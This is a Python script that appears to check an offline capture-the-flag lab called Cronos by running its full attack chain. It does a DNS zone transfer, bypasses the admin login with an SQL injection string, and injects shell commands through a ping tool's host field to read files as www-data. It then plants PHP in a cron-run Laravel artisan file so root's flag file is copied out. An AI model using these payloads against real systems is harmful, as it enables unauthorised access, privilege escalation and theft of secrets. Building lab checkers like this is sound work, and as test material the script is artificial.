#!/usr/bin/env python3
"""Network-only stage test: fresh-target DNS, SQLi, www-data and root Challenge paths."""
import os,time,shlex,socket
import requests
import dns.query,dns.zone,dns.resolver,dns.reversename,dns.rdatatype

IP=socket.gethostbyname("cronos-target")
BASE="http://cronos-target"
FLAGS={k:os.environ["FLAG_"+k.upper()] for k in ("dns","sql","user","root")}
STAGE=os.environ.get("CRONOS_STAGE","root").lower()
demand_stages={"dns","sql","user","root"}
if STAGE not in demand_stages: raise SystemExit("CRONOS_STAGE must be dns, sql, user or root")
def demand(ok,msg):
    if not ok:raise AssertionError(msg)

# No privileged target filesystem access; only actual DNS over the network.
resolver=dns.resolver.Resolver(configure=False)
resolver.nameservers=[IP]
resolver.timeout=3
resolver.lifetime=7
reverse=dns.reversename.from_address(IP)
ptr=[str(x.target).rstrip(".") for x in resolver.resolve(reverse,"PTR")]
demand("ns1.cronos.test" in ptr,"Reverse PTR does not identify nameserver")
zone=dns.zone.from_xfr(dns.query.xfr(IP,"cronos.test",timeout=8))
names={str(x) for x in zone.nodes}
demand("admin" in names and "www" in names and "_stage" in names,"AXFR missing original vhost or stage TXT")
txt=zone.find_rdataset("_stage",dns.rdatatype.TXT)
demand(any(FLAGS["dns"] in t.to_text() for t in txt),"DNS Flag not from real BIND zone")
print("PASS 01: real reverse PTR + TCP AXFR reveals admin VHost and DNS Flag",flush=True)
if STAGE == "dns":
    print("PASS: independent DNS Challenge stopped after its own Flag",flush=True)
    raise SystemExit(0)

home=requests.get(BASE+"/",timeout=12)
demand(home.status_code==200 and "Apache" in home.text,"Default IP landing missing")
laravel=requests.get(BASE+"/",headers={"Host":"cronos.test"},timeout=15)
resource_links=("https://laravel.com/docs","https://laracasts.com","https://laravel-news.com","https://forge.laravel.com","https://github.com/laravel/laravel")
demand(laravel.status_code==200 and "Cronos" in laravel.text
       and all(x.lower() in laravel.text.lower() for x in ("Documentation","Laracasts","News","Forge","GitHub"))
       and all(x in laravel.text for x in resource_links),
       "Cronos public Laravel landing page or its original resource links are missing")
css=requests.get(BASE+"/cronos.css",headers={"Host":"cronos.test"},timeout=12)
demand(css.status_code==200 and ".landing" in css.text,"Cronos landing page stylesheet is not served by the Laravel VHost")
front_controller=requests.get(BASE+"/index.php",headers={"Host":"cronos.test"},timeout=15)
demand(front_controller.status_code==200 and "Cronos" in front_controller.text,"Laravel index.php front controller is unavailable")
www=requests.get(BASE+"/",headers={"Host":"www.cronos.test"},timeout=15)
demand(www.status_code==200 and "Cronos" in www.text,"www.cronos.test does not serve the public Cronos page")

http=requests.Session()
http.headers.update({"Host":"admin.cronos.test"})
admin=http.get(BASE+"/",timeout=12)
demand(admin.status_code==200 and all(x in admin.text for x in ("Login","UserName :","Password :","Submit","Advertisement","offline lab")),
       "Admin login page or original Advertisement slot is missing")
css=http.get(BASE+"/style.css",timeout=12)
demand(css.status_code==200 and ".ad-panel" in css.text,"Admin stylesheet is not served")
unauth=http.get(BASE+"/welcome.php",allow_redirects=False,timeout=12)
demand(unauth.status_code in (301,302,303) and "index.php" in unauth.headers.get("Location",""),"Auth boundary missing")
bad=http.post(BASE+"/index.php",data={"username":"admin","password":"wrong"},timeout=12)
demand("invalid" in bad.text.lower(),"Wrong password should fail")
p=http.post(BASE+"/index.php",data={"username":"' or 1=1-- -","password":"x"},timeout=12)
demand(p.status_code==200 and "Net Tool v0.1" in p.text,"Native mysqli SQL injection bypass failed")
demand(FLAGS["sql"] in p.text,"DB-backed authenticated notice Flag missing")
demand(all(x in p.text for x in ('name="command"','value="traceroute"','value="ping -c 1"','name="host"','value="8.8.8.8"','value="Execute!"','Sign Out')),
       "Net Tool form controls or Sign Out link are incomplete")
print("PASS 02: admin login, Advertisement slot, real session and DB-backed notice Flag",flush=True)
if STAGE == "sql":
    print("PASS: independent Admin Access Challenge stopped after cumulative DNS + SQL Flags",flush=True)
    raise SystemExit(0)

normal=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1"},timeout=12)
demand(normal.status_code==200 and ("bytes from" in normal.text.lower() or "min/avg" in normal.text.lower()),"Real ping unavailable")
trace=http.post(BASE+"/welcome.php",data={"command":"traceroute","host":"127.0.0.1"},timeout=18)
demand(trace.status_code==200 and "127.0.0.1" in trace.text,"Real traceroute unavailable")
cmd=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; id; cat /home/noulis/user.txt"},timeout=12)
demand(cmd.status_code==200 and "uid=33(www-data)" in cmd.text and FLAGS["user"] in cmd.text,
       f"Actual www-data command injection or User Flag missing: HTTP {cmd.status_code}, UID visible={'uid=33(www-data)' in cmd.text}, expected flag visible={FLAGS['user'] in cmd.text}")
print("PASS 03: normal ping/traceroute and PHP exec argument injection; www-data gets User Flag",flush=True)
if STAGE == "user":
    print("PASS: independent Net Tool Challenge stopped after cumulative DNS + SQL + User Flags",flush=True)
    raise SystemExit(0)

# Emulate malicious editing of the real Laravel artisan PHP file through www-data.
# Keep the genuine Laravel application and append a short root-only proof action
# at its PHP opening tag, exactly the writable-file cron trust boundary.
inject='$p="/var/www/laravel/artisan"; $s=file_get_contents($p); $needle="<?php"; $payload="<?php file_put_contents(\\\"/tmp/cronos-root-proof\\\",file_get_contents(\\\"/root/root.txt\\\"));"; if(strpos($s,"cronos-root-proof")===false) file_put_contents($p,str_replace($needle,$payload,$s));'
payload="127.0.0.1; php -r "+shlex.quote(inject)
before=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; cat /root/root.txt 2>/dev/null"},timeout=14)
demand(FLAGS["root"] not in before.text,"Root Flag readable by www-data before cron execution")
attack=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":payload},timeout=14)
demand(attack.status_code==200,"Cannot reach command injection to alter writable artisan")
root_found=False
for t in range(100):
    probe=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; cat /tmp/cronos-root-proof 2>/dev/null"},timeout=14)
    if FLAGS["root"] in probe.text:
        root_found=True
        print("PASS 04: real root cron executed www-data-owned Laravel artisan and wrote exact Root Flag",flush=True)
        break
    time.sleep(1)
demand(root_found,"Root cron execution not observed within 100 seconds")

logout=http.get(BASE+"/logout.php",allow_redirects=False,timeout=12)
demand(logout.status_code in (301,302,303) and "index.php" in logout.headers.get("Location",""),"Sign Out link did not return to the login page")
after_logout=http.get(BASE+"/welcome.php",allow_redirects=False,timeout=12)
demand(after_logout.status_code in (301,302,303) and "index.php" in after_logout.headers.get("Location",""),"Session remained active after Sign Out")
print("PASS 05: Sign Out invalidates the session and returns to login",flush=True)
